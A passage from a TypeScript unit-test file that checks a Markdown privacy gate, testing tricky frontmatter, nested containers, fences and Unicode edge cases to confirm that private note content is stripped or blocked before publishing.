			expect(fnAtxHeadingRes.allowed).toBe(true);
			expect(fnAtxHeadingRes.strippedBlockCount).toBe(1);
			expect(fnAtxHeadingRes.transformedContent).not.toContain('S');

			// 64A1P1-1: quoted compact `"publish":true` and `'publish':true` rejected; `"publish": true` allowed
			expect(evaluatePrivacyGate('n.md', '---\n"publish":true\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', "---\n'publish':true\n---\nbody", publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n"publish": true\n---\nbody', publishGate).allowed).toBe(true);

			// 64A1P1-2: hyphen-apostrophe in plain scalar and tag before escaped key in unclosed frontmatter
			expect(
				evaluatePrivacyGate('n.md', '---\n{song: rock-\'n-roll, "priv\\u0061te": true}\nbody', gate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\n!!str "priv\\u0061te": true\nbody', gate).allowed,
			).toBe(false);

			// 64A1P1-3 & 64A1P1-4: adjacent `:` after flow-collection key and hyphen-prefixed key after empty `private:`
			expect(evaluatePrivacyGate('n.md', '---\nmeta: {[a]:"x, }"}\n---\nbody', gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', '---\nsync:\n-draft: x\n---\nbody', gate).allowed).toBe(true);

			// 64A1P2-1: new blockquote outside list/footnote interrupts paragraph (fails closed); valid lazy quote-list-quote continues
			const listQuoteTableLeak = [
				'<!-- gitweave:private -->',
				'- > | a | b |',
				'> | - | - |',
				'> secret `x',
				'> y <!-- /gitweave:private --> z ` public',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', listQuoteTableLeak, gate).allowed).toBe(false);

			const fnQuoteTableLeak = [
				'<!-- gitweave:private -->',
				'[^1]: > | a | b |',
				'> | - | - |',
				'> secret `x',
				'> y <!-- /gitweave:private --> z ` public',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fnQuoteTableLeak, gate).allowed).toBe(false);

			const validLazyQuoteListQuote = [
				'> - > a',
				'> b',
				'',
				'%%private',
				'secret',
				'%%',
			].join('\n');
			const validLazyQLQRes = evaluatePrivacyGate('n.md', validLazyQuoteListQuote, gate);
			expect(validLazyQLQRes.allowed).toBe(true);
			expect(validLazyQLQRes.strippedBlockCount).toBe(1);

			// 64A1P2-2: continuation close lines starting with `2. `, `    - `, or `    [^1]: ` do not strip prefix for GFM table boundary
			for (const closeLine of [
				'2. | a <!-- /gitweave:private --> | b |',
				'    - | a <!-- /gitweave:private --> | b |',
				'    [^1]: | a <!-- /gitweave:private --> | b |',
			]) {
				const doc = ['foo <!-- gitweave:private --> secret `x', closeLine, '| - | - |', 'tail ` public'].join(
					'\n',
				);
				expect(evaluatePrivacyGate('n.md', doc, gate).allowed).toBe(false);
			}

			// 64A1P3-1: outer quote-only blank line pops exited shallower list frame; list inside same quote survives
			const quoteBlankListLeak = ['- a', '>', '  <div>', '`%%private`', 'secret'].join('\n');
			expect(evaluatePrivacyGate('n.md', quoteBlankListLeak, gate).allowed).toBe(false);

			const quoteBlankSameQuoteList = [
				'> - a',
				'>',
				'>   text',
				'',
				'%%private',
				'secret',
				'%%',
			].join('\n');
			const quoteBlankSameRes = evaluatePrivacyGate('n.md', quoteBlankSameQuoteList, gate);
			expect(quoteBlankSameRes.allowed).toBe(true);
			expect(quoteBlankSameRes.strippedBlockCount).toBe(1);

			// 64A1P3-2: outer fence closes exited footnote and Type 7 guard persists via pendingOuterType67Desync
			const fenceExitedFnLeak = [
				'[^1]: note',
				'```',
				'code',
				'```',
				'    x',
				'<foo>',
				'```',
				'```',
				'`%%private`',
				'secret',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fenceExitedFnLeak, gate).allowed).toBe(false);

			// 65A1P1-1: NBSP after colon, in key, or before `#` comment does not satisfy requirePublishFrontmatter
			expect(evaluatePrivacyGate('n.md', '---\npublish:\u00a0true\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\npublish\u00a0: true\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\npublish: true\u00a0# note\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\npublish: true # note\n---\nbody', publishGate).allowed).toBe(true);

			// 65A1P1-2: root-level bare scalar without colon in mapping frontmatter fails closed
			expect(evaluatePrivacyGate('n.md', '---\npublish: true\nstray text\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nstray text\npublish: true\n---\nbody', publishGate).allowed).toBe(false);

			// 65A1P1-3: unclosed frontmatter with tag, anchor, or explicit `?` before gate key fails closed
			expect(evaluatePrivacyGate('n.md', '---\n!!str private: true\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n&a private: true\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n? private\n: true\nbody', gate).allowed).toBe(false);

			// 65A1P1-4 & 65A1P1-5: unbalanced `publish": true` rejected; multi-line flow JSON key + adjacent `:` allowed
			expect(evaluatePrivacyGate('n.md', '---\npublish": true\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nmeta: {"a"\n  :"x, }"}\n---\nbody', gate).allowed).toBe(true);

			// 65A1P2-1: over-indented lazy `>` lines continue paragraph (fail closed); 0-3 col `>` interrupts cleanly
			const lazyQuoteWideList = [
				'100. > text %%private%% secret `x',
				'     > y %%/private%% z',
				'    > w ` tail',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lazyQuoteWideList, gate).allowed).toBe(false);

			const lazyQuoteHeading = [
				'> text %%private%% secret `x',
				'> y %%/private%% z',
				'    > # w ` tail',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lazyQuoteHeading, gate).allowed).toBe(false);

			const validNonLazyQuoteInterrupt = [
				'100. > text %%private secret `x',
				'     > y %%/private%% z',
				'   > w ` tail',
			].join('\n');
			const validNonLazyRes = evaluatePrivacyGate('n.md', validNonLazyQuoteInterrupt, gate);
			expect(validNonLazyRes.allowed).toBe(true);
			expect(validNonLazyRes.strippedBlockCount).toBe(1);

			// 65A1P3-1: private opener at end of paragraph's first line still marks line 2 close as continuation
			const eolOpenerContTable = [
				'foo <!-- gitweave:private -->',
				'2. | use `<!-- /gitweave:private --> | b',
				'--- | ---',
				'secret2 `<!-- /gitweave:private -->` tail',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', eolOpenerContTable, gate).allowed).toBe(false);

			// 65A1P3-2: private-start lines inside open outer paragraph still update outerParaLines so stale table header cannot form
			const staleTableHeaderAfterPrivate = [
				'foo | bar <!-- gitweave:private -->',
				'x <!-- /gitweave:private -->',
				'--- | ---',
				'`a` <!-- gitweave:private -->use `<!-- /gitweave:private --> z',
				'secret2 `<!-- /gitweave:private -->` t',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', staleTableHeaderAfterPrivate, gate).allowed).toBe(false);

			// 66A1P1-1: edge NBSP on publish line rejected
			expect(evaluatePrivacyGate('n.md', '---\npublish: true\u00a0\n---\nbody', publishGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n\u00a0publish: true\n---\nbody', publishGate).allowed).toBe(false);

			// 66A1P1-2: JSON frontmatter publish key/value whitespace parity
			expect(evaluatePrivacyGate('n.md', '---\n{" publish": true}\n---\nbody', publishGate).allowed).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\n{"publish": "\u00a0true"}\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n{"publish": true}\n---\nbody', publishGate).allowed).toBe(true);

			// 66A1P1-3 & 66A1P1-4: root sequence + key and compact-colon non-gate scalar + key are malformed
			expect(evaluatePrivacyGate('n.md', '---\n- foo\npublish: true\n---\nbody', publishGate).allowed).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ndate:2024-01-01\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true\ndate:2024-01-01\n---\nbody', publishGate).allowed,
			).toBe(false);

			// 66A1P1-5: single-line root flow sequences and `- {"private":true}` fail closed
			expect(evaluatePrivacyGate('n.md', '---\n[private: true]\n---\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n[{"private": true}]\n---\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n- {"private":true}\n---\nbody', gate).allowed).toBe(false);

			// 66A1P1-6 & 66A1P1-7: unclosed commented/escaped explicit `?` keys fail closed, and `{!` runs linearly
			expect(evaluatePrivacyGate('n.md', '---\n? private # note\n: true\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n? "priv\\u0061te"\n: true\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', "---\n? 'pri''vate' # note\n: true\nbody", gate).allowed).toBe(false);
			{
				const t0 = Date.now();
				const advBraceBang = `---\n${'{!'.repeat(40000)}`;
				expect(evaluatePrivacyGate('n.md', advBraceBang, gate).allowed).toBe(true);
				expect(Date.now() - t0).toBeLessThan(2000);
			}

			// 66A1P2-1: depth-filtered list base lets valid quote-nested heading inside 4-col list interrupt cleanly
			const listQuoteNestedHeading = [
				'-   > - see `x',
				'    >   # Title <!-- gitweave:private -->s<!-- /gitweave:private -->',
				'    >   tail ` end',
			].join('\n');
			const listQuoteHeadingRes = evaluatePrivacyGate('n.md', listQuoteNestedHeading, gate);
			expect(listQuoteHeadingRes.allowed).toBe(true);
			expect(listQuoteHeadingRes.strippedBlockCount).toBe(1);
			expect(listQuoteHeadingRes.transformedContent).not.toContain('>s<');

			// 66A1P2-2: container-relative quote indent preserves inner list frames inside 4-col list blockquote
			const wideListQuoteInnerListLeak = [
				'<!-- gitweave:private -->',
				'-   > - a',
				'    > - b',
				'    >',
				'    >     c ` d',
				'    >     e <!-- /gitweave:private --> f ` g',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', wideListQuoteInnerListLeak, gate).allowed).toBe(false);

			// 66A1P2-3: over-indented lazy `> ``` ` does not open a false container fence
			const lazyQuoteFenceControl = [
				'> text',
				'     > ```',
				'> <!-- gitweave:private -->s<!-- /gitweave:private -->',
			].join('\n');
			const lazyQuoteFenceRes = evaluatePrivacyGate('n.md', lazyQuoteFenceControl, gate);
			expect(lazyQuoteFenceRes.allowed).toBe(true);
			expect(lazyQuoteFenceRes.strippedBlockCount).toBe(1);

			// 66A1P2 bonus (:4267-4270): nested bare empty list `-   -` inside private block tracks inner indent
			const privNestedWideBareList = [
				'<!-- gitweave:private -->',
				'-   -',
				'      c ` d',
				'      e <!-- /gitweave:private --> f ` g',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privNestedWideBareList, gate).allowed).toBe(false);

			// 66A1P3-1: pseudo-fence inside private paragraph preserves outer ambiguity flags & outerParaLines
			const pseudoFencePreservesFlags = [
				'$x ` y$ z ` %%private s',
				'    ~~~',
				'    ~~~',
				'%% foo',
				'` <!-- gitweave:private -->` secret `<!-- /gitweave:private -->`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoFencePreservesFlags, gate).allowed).toBe(false);

			// 66A1P3-2: early close return builds outerParaIndexRef when privateParaOpen continues
			const earlyReturnBuildsParaIndex = [
				'%%private s',
				'    ~~~',
				'    ~~~',
				'%% foo',
				'2. bar %%private ` %% c',
				'3. ` <!-- gitweave:private -->` secret `<!-- /gitweave:private -->`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', earlyReturnBuildsParaIndex, gate).allowed).toBe(false);

			// 67A1P1-1: nested/next-line flow collections in root sequence items fail closed
			expect(evaluatePrivacyGate('n.md', '---\n- - {"private":true}\n---\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n-\n  {"private":true}\n---\nbody', gate).allowed).toBe(false);

			// 67A1P1-2: unterminated verbatim tags `[!<,!<,...` stay strictly linear in both closed and unclosed paths
			{
				const t0 = Date.now();
				const manyTags = `[${'!<,'.repeat(25000)}`;
				expect(evaluatePrivacyGate('n.md', `---\n${manyTags}`, gate).allowed).toBe(true);
				expect(evaluatePrivacyGate('n.md', `---\nmeta: ${manyTags}\n---\nbody`, gate).allowed).toBe(false);
				expect(Date.now() - t0).toBeLessThan(2000);
			}

			// 67A1P1-3: unclosed frontmatter detects gate keys adjacent to NBSP
			expect(evaluatePrivacyGate('n.md', '---\n\u00a0private: true\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nprivate\u00a0: true\nbody', gate).allowed).toBe(false);

			// 67A1P1-4: custom gate keys whose lowercase form expands UTF-16 length (Turkish İ) match in unclosed and compact colon forms
			const turkishGate = { ...gate, excludeFrontmatterKey: 'EŞİTLE' };
			expect(evaluatePrivacyGate('n.md', '---\nEŞİTLE: false\nbody', turkishGate).allowed).toBe(false);
			const turkishColonGate = { ...gate, excludeFrontmatterKey: 'x:EŞİTLE' };
			expect(evaluatePrivacyGate('n.md', '---\nx:EŞİTLE:false\n---\nbody', turkishColonGate).allowed).toBe(false);

			// 67A1P1-5: NBSP inside a YAML comment on `publish: true` does not falsely block a valid note
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true # reviewed\u00a0\n---\nbody', publishGate).allowed,
			).toBe(true);

			// 67A1P1-6: split explicit `?` keys in unclosed frontmatter fail closed
			expect(evaluatePrivacyGate('n.md', '---\n?\n  private\n: true\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n? >-\n  private\n: true\nbody', gate).allowed).toBe(false);

			// 67A1P2-1: relative quote overflow in computeParagraphScopeEnd allows valid footnote heading inside wide list
			const wideListFootnoteHeading = [
				'10. item',
				'',
				'    > [^1]: # Budget `Q3',
				'    > see <!--gitweave:private-->secret<!--/gitweave:private--> and ` ok',
			].join('\n');
			const wideListFnRes = evaluatePrivacyGate('n.md', wideListFootnoteHeading, gate);
			expect(wideListFnRes.allowed).toBe(true);
			expect(wideListFnRes.strippedBlockCount).toBe(1);
			expect(wideListFnRes.transformedContent).not.toContain('secret');

			// 67A1P2-2: private-mode footnote inside wide list blockquote still catches fence-wrapped closer
			const wideListPrivateFnFence = [
				'10. item',
				'',
				'    <!--gitweave:private-->',
				'    > [^1]: ```',
				'    >     <!--/gitweave:private-->',
				'    >',
				'    >     still secret',
				'    >     ```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', wideListPrivateFnFence, gate).allowed).toBe(false);

			// 67A1P3-1: pseudo-fence stops when paragraph is interrupted or ends at blank line (tilde, backtick, blank-line variants + valid 4-space pseudo-fence control)
			const pseudoFenceTildeLeak = ['%%private', 'para', '2. ~~~', '   ~~~', '%%', 'SECRET', '~~~', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoFenceTildeLeak, gate).allowed).toBe(false);

			const pseudoFenceTickLeak = ['%%private', 'para', '2. ```', '   ```', '%%', 'SECRET', '```', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoFenceTickLeak, gate).allowed).toBe(false);

			const pseudoFenceBlankLeak = [
				'%%private',
				'para',
				'2. ~~~',
				'',
				'   ~~~',
				'%%',
				'SECRET',
				'~~~',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoFenceBlankLeak, gate).allowed).toBe(false);

			const validIndentedPseudoFence = ['%%private', 'para', '    ~~~', '    ~~~', '%%', 'public'].join('\n');
			const validPseudoRes = evaluatePrivacyGate('n.md', validIndentedPseudoFence, gate);
			expect(validPseudoRes.allowed).toBe(true);
			expect(validPseudoRes.strippedBlockCount).toBe(1);
			expect(validPseudoRes.transformedContent).toContain('public');

			// 68A1P1-1: Unicode final sigma and astral cased letters match in unclosed and compact colon gate keys
			const greekGate = { ...gate, excludeFrontmatterKey: 'ΙΔΙΩΤΙΚΟΣ' };
			expect(evaluatePrivacyGate('n.md', '---\nΙΔΙΩΤΙΚΟΣ: false\nbody', greekGate).allowed).toBe(false);
			const greekNsGate = { ...gate, excludeFrontmatterKey: 'ns:ΙΔΙΩΤΙΚΟΣ' };
			expect(evaluatePrivacyGate('n.md', '---\nns:ΙΔΙΩΤΙΚΟΣ:false\n---\nbody', greekNsGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nns:ΙΔΙΩΤΙΚΟΣ: false\n---\nbody', greekNsGate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nns:ΙΔΙΩΤΙΚΟΣ: true\n---\nbody', greekNsGate).allowed).toBe(true);
			const deseretGate = { ...gate, excludeFrontmatterKey: '𐐀𐐁' };
			expect(evaluatePrivacyGate('n.md', '---\n𐐀𐐁: true\nbody', deseretGate).allowed).toBe(false);

			// 68A1P1-2: unclosed split explicit `?` keys with extra whitespace, tag, anchor, or escaped quote break fail closed
			for (const raw of [
				'---\n?  |-\n  private\n: true',
				'---\n?  # note\n  private\n: true',
				'---\n? !!str |-\n  private\n: true',
				'---\n? &a\n  private\n: true',
				'---\n? "pri\\\n  vate"\n: true',
			]) {
				expect(evaluatePrivacyGate('n.md', raw, gate).allowed).toBe(false);
			}

			// 68A1P1-3: unclosed flow-mapping keys separated from `:` by newline, comment, or blank line fail closed; normal prose after thematic break stays allowed
			for (const raw of [
				'---\n{ "private"\n: true }\nbody',
				'---\n{ private\n: true }\nbody',
				'---\n{ "private" # c\n:true }\nbody',
				'---\n{\n  "private"\n\n  : true\n}\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', raw, gate).allowed).toBe(false);
			}
			expect(evaluatePrivacyGate('n.md', '---\nprivate\n\nJust normal prose after thematic break.', gate).allowed).toBe(
				true,
			);

			// 68A1P3-1: over-indented closer (5 cols after 2-col opener, or 7 cols inside 2-col list) cannot close a real private fence early; valid 0-col / tab-after-quote closers work
			const overIndentedPrivateFenceLeak = [
				'%%private',
				'  ~~~',
				'     ~~~',
				'%%',
				'SECRET',
				'~~~',
				'%%',
				'public',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', overIndentedPrivateFenceLeak, gate).allowed).toBe(false);

			const listOverIndentedPrivateFenceLeak = [
				'%%private',
				'- item',
				'    ~~~',
				'       ~~~',
				'%%',
				'SECRET',
				'  ~~~',
				'%%',
				'public',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', listOverIndentedPrivateFenceLeak, gate).allowed).toBe(false);

			const validDedentPrivateFence = ['%%private', '  ~~~', '~~~', '%%', 'public'].join('\n');
			const validDedentRes = evaluatePrivacyGate('n.md', validDedentPrivateFence, gate);
			expect(validDedentRes.allowed).toBe(true);
			expect(validDedentRes.strippedBlockCount).toBe(1);

			// 68A1P3-2: private footnote definition pushes inner list frames so 8-col list paragraphs track backticks and fail closed
			const privateFootnoteListLeak = [
				'<!-- gitweave:private -->',
				'[^1]: - foo',
				'',
				'        secret ` x',
				'        <!-- /gitweave:private --> tail ` still private',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateFootnoteListLeak, gate).allowed).toBe(false);

			// 68A1P3-3: pseudo-fence skips container-exit check so valid notes with 0-col continuation or blank after quoted pseudo-fence stay allowed
			const validPseudoCont = ['%%private', 'para', '    ~~~', 'more', '', 'end', '%%', 'public'].join('\n');
			expect(evaluatePrivacyGate('n.md', validPseudoCont, gate).allowed).toBe(true);
			const validQuotedPseudoBlank = ['%%private', '> para', '>     ~~~', '', 'end', '%%', 'public'].join('\n');
			expect(evaluatePrivacyGate('n.md', validQuotedPseudoBlank, gate).allowed).toBe(true);

			// 68A1P3-4: dropping a pseudo-fence on a blank line clears quoted list frames so subsequent indented code is not misread as paragraph backticks
			const validPseudoDropClearsQuoteList = [
				'<!-- gitweave:private -->',
				'> - foo',
				'        ~~~',
				'',
				'>     code ` x',
				'>     <!-- /gitweave:private --> tail `',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', validPseudoDropClearsQuoteList, gate).allowed).toBe(true);

			// 69A1P1-1: lone-comma value is not treated as empty, so indented `private: true` fails closed
			expect(evaluatePrivacyGate('n.md', '---\ntitle: ,\n  private: true\n---\nbody', gate).allowed).toBe(false);

			// 69A1P1-2: unterminated quotes/flows in zero-indent sequences, indented sequences, and nested maps fail closed; valid multiline nested quotes and nested block scalars stay allowed
			const pubGate = { ...gate, requirePublishFrontmatter: true };
			for (const raw of [
				'---\naliases:\n- "draft\npublish: true\n---\nbody',
				'---\naliases:\n  - "draft\npublish: true\n---\nbody',
				'---\nmeta:\n  a: "draft\npublish: true\n---\nbody',
				'---\nmeta:\n  a: [x\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', raw, pubGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\naliases:\n- "hello\n  world"\n- "second"\npublish: true\n---\nbody', pubGate)
					.allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\nmeta:\n  desc: |\n    "unclosed literal\npublish: true\n---\nbody', pubGate)
					.allowed,
			).toBe(true);

			// 69A1P3-1: synthetic paragraph from line-leading `<!-- gitweave:private -->` fails closed on non-one ordered list, bare empty list, GFM delimiter row, and standalone Type 7 HTML tag
			const synNonOneOrderedLeak = [
				'<!-- gitweave:private -->',
				'2. x',
				'   ```',
				'text',
				'```',
				'<!-- /gitweave:private --> leaked',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', synNonOneOrderedLeak, gate).allowed).toBe(false);

			const synFalseTableLeak = [
				'<!-- gitweave:private -->',
				'|-|',
				'a `',
				'b <!-- /gitweave:private --> leaked `',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', synFalseTableLeak, gate).allowed).toBe(false);

			const synType7Leak = [
				'<!-- gitweave:private -->',
				'<span>',
				'```',
				'',
				'x',
				'```',
				'<!-- /gitweave:private --> leaked',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', synType7Leak, gate).allowed).toBe(false);

			const synBareEmptyList = [
				'<!-- gitweave:private -->',
				'-',
				'<!-- /gitweave:private -->',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', synBareEmptyList, gate).allowed).toBe(false);

			const validHtmlPrivateList = ['<!-- gitweave:private -->', '- private bullet', '<!-- /gitweave:private -->', 'public'].join('\n');
			expect(evaluatePrivacyGate('n.md', validHtmlPrivateList, gate).allowed).toBe(true);

			// 69A1P3-2: potential lazy non-one ordered marker updates privateListStack so prior list frame does not allow over-indented fence closer
			const nonOneListReplacesFrameLeak = [
				'%%private',
				'- a',
				'2. b',
				'',
				'  ```',
				'     ```',
				'secret %% leaked',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', nonOneListReplacesFrameLeak, gate).allowed).toBe(false);

			// 69A1P3-3: pseudo-fence quote-only blank line runs updatePrivateListStackForLine to pop exited shallower list frames
			const pseudoQuoteBlankPopsListLeak = [
				'%%private',
				'- > a',
				'  >     ~~~',
				'>',
				'  ```',
				'     ```',
				'secret %% leaked',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoQuoteBlankPopsListLeak, gate).allowed).toBe(false);

			// 69A1P3-4: lazy list marker inside open private paragraph cannot start a false footnote or HTML block
			const lazyListFalseFootnoteLeak = [
				'%%private',
				'2. [^1]: x',
				'       ~~~',
				'       `',
				'       ~~~',
				'%% leaked `',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lazyListFalseFootnoteLeak, gate).allowed).toBe(false);

			const lazyListFalseHtmlLeak = [
				'%%private',
				'2. <div>',
				'   `',
				'%% x',
				'leaked `',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lazyListFalseHtmlLeak, gate).allowed).toBe(false);

			// 69A1P3-5: same-line close-then-reopen preserves private footnote context so footnote fences stay real fences
			const sameLineReopenFootnoteLeak = [
				'<!-- gitweave:private -->',
				'',
				'[^1]: a',
				'    b <!-- /gitweave:private --><!-- gitweave:private -->',
				'    ```',
				'',
				'    <!-- /gitweave:private --> leaked',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', sameLineReopenFootnoteLeak, gate).allowed).toBe(false);

			// 70A1P1-1: tagged/anchored nested values preserve colons inside quotes/flows and still reject unterminated quotes
			expect(
				evaluatePrivacyGate('n.md', '---\ndefaults:\n  - &d {name: "x"}\npublish: true\n---\nbody', pubGate).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\nitems:\n  - !!str "He said: \'hi\' there"\npublish: true\n---\nbody', pubGate)
					.allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\nfoo:\n  - !!str "Note: hello\npublish: true\n---\nbody', pubGate).allowed,
			).toBe(false);

			// 70A1P1-2: block scalar in compact sequence mapping (`- desc: |` / `- - |`) uses key/last-indicator column so sibling keys are scanned
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nitems:\n  - desc: |\n      text\n    title: "unterminated\npublish: true\n---\nbody',
					pubGate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nitems:\n  - - |\n      text\n    - "unterminated\npublish: true\n---\nbody',
					pubGate,
				).allowed,
			).toBe(false);

			// 70A1P1-3: nested multi-line quotes check parent collection column (rejecting `  a: "start\n  b: end"` while keeping `foo:\n  "start\n  end"`)
			expect(
				evaluatePrivacyGate('n.md', '---\nfoo:\n  a: "start\n  b: end"\npublish: true\n---\nbody', pubGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nfoo:\n  "start\n  end"\npublish: true\n---\nbody', pubGate).allowed,
			).toBe(true);

			// 70A1P1-4: valid continuations of nested plain scalars starting with `[` or `"` stay allowed
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\ndescription:\n  See the\n  [docs] page for details\npublish: true\n---\nbody',
					pubGate,
				).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nmeta:\n  bar: some text\n    "quoted" words\n  baz: 2\npublish: true\n---\nbody',
					pubGate,
				).allowed,
			).toBe(true);

			// 70A1P1-5: mapping line after an indented/sequence scalar fails closed
			for (const raw of [
				'---\ntitle:\n  My note\n  private: true\n---\nbody',
				'---\ntitle:\n  "My note"\n  private: true\n---\nbody',
				'---\ntitle:\n- x\n  private: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', raw, gate).allowed).toBe(false);
			}

			// 70A1P1-6: Unicode whitespace value (`\u00A0` / `\u3000`) is not treated as empty
			expect(evaluatePrivacyGate('n.md', '---\ntitle: \u00A0\n  private: true\n---\nbody', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\ntitle: \u3000\n  private: true\n---\nbody', gate).allowed).toBe(false);

			// 70A1P3-1: same-line reopen after line-leading `<!-- /gitweave:private -->` keeps synthetic flag (Obsidian and HTML forms)
			const sameLineReopenObsLeak = [
				'<!-- gitweave:private -->',
				'one',
				'',
				'<!-- /gitweave:private --> %%private',
				'2. ~~~',
				'   secret',
				'',
				'   %%/private%%',
				'   MORE SECRET',
				'   ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', sameLineReopenObsLeak, gate).allowed).toBe(false);

			const sameLineReopenHtmlLeak = [
				'<!-- gitweave:private -->',
				'one',
				'<!-- /gitweave:private --><!-- gitweave:private -->',
				'2. ~~~',
				'   secret',
				'',
				'   <!-- /gitweave:private -->',
				'   MORE SECRET',
				'   ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', sameLineReopenHtmlLeak, gate).allowed).toBe(false);

			// 70A1P3-2: footnote-leading private opener sets synthetic flag
			const fnLeadingOpenerLeak = [
				'[^1]: <!-- gitweave:private -->',
				'    2. ~~~',
				'       secret',
				'',
				'       <!-- /gitweave:private -->',
				'       MORE SECRET',
				'       ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fnLeadingOpenerLeak, gate).allowed).toBe(false);

			// 70A1P3-3: private GFM table state survives same-line close and reopen
			const sameLineReopenTableLeak = [
				'<!-- gitweave:private -->',
				'| a | b |',
				'| - | - |',
				'| 1 | <!-- /gitweave:private --> %%private',
				'2. ~~~',
				'   secret',
				'',
				'   %%/private%%',
				'   MORE SECRET',
				'   ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', sameLineReopenTableLeak, gate).allowed).toBe(false);

			// 70A1P3-4: setext underline after synthetic opener fails closed, and opener HTML text does not pollute link-ref-def check
			const synSetextDirectLeak = [
				'<!-- gitweave:private -->',
				'===',
				'2. ~~~',
				'   ~~~',
				'<!-- /gitweave:private -->',
				'MORE SECRET',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', synSetextDirectLeak, gate).allowed).toBe(false);

			const synSetextLinkRefLeak = [
				'<!-- gitweave:private --> foo',
				'[a]: /url',
				'===',
				'2. ~~~',
				'   ~~~',
				'<!-- /gitweave:private -->',
				'MORE SECRET',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', synSetextLinkRefLeak, gate).allowed).toBe(false);

			// 70A1P3-5: non-paragraph footnote body (`# Heading`) is not reopened as a private paragraph
			const fnHeadingOpenerLeak = [
				'[^1]: # Heading <!-- gitweave:private -->',
				'    2. ~~~',
				'       secret',
				'',
				'       <!-- /gitweave:private -->',
				'       MORE SECRET',
				'       ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', fnHeadingOpenerLeak, gate).allowed).toBe(false);

			// 70A1P3-6: lazy non-one ordered marker updates privateParaBaseIndentCols so under-indented `===` does not close paragraph as setext
			const staleBaseIndentSetextLeak = [
				'<!-- gitweave:private -->',
				'- a',
				'2. b',
				'  ===',
				'   5. ~~~',
				'      ~~~',
				'   <!-- /gitweave:private -->',
				'MORE SECRET',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', staleBaseIndentSetextLeak, gate).allowed).toBe(false);

